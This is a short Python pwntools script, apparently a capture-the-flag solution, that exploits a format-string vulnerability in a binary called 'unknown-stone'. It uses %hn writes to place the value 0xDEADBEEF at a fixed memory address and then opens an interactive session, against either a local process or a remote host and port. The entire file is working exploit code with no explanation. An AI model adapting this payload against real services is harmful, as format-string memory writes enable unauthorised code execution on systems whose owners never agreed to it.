from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./unknown-stone"
exe = ELF(_path)
_arch = 64
context.arch = 'amd64'

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

chall = conn()

def _op(_rgx, _data):
    chall.sendafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

_win = 0x401166
_scr = 0x404038

def main():
    payload = b'%' + str(0xBEEF).encode() + b'c' + b'%10$hn'
    payload += b'%' + str(0xDEAD - 0xBEEF).encode() + b'c' + b'%11$hn'
    payload += b'a' * (8 - (len(payload) % 8))
    payload += p(_scr) + p(_scr + 2)
    chall.sendlineafter(b'name:', payload)
    check()

if __name__ == "__main__":
    main()
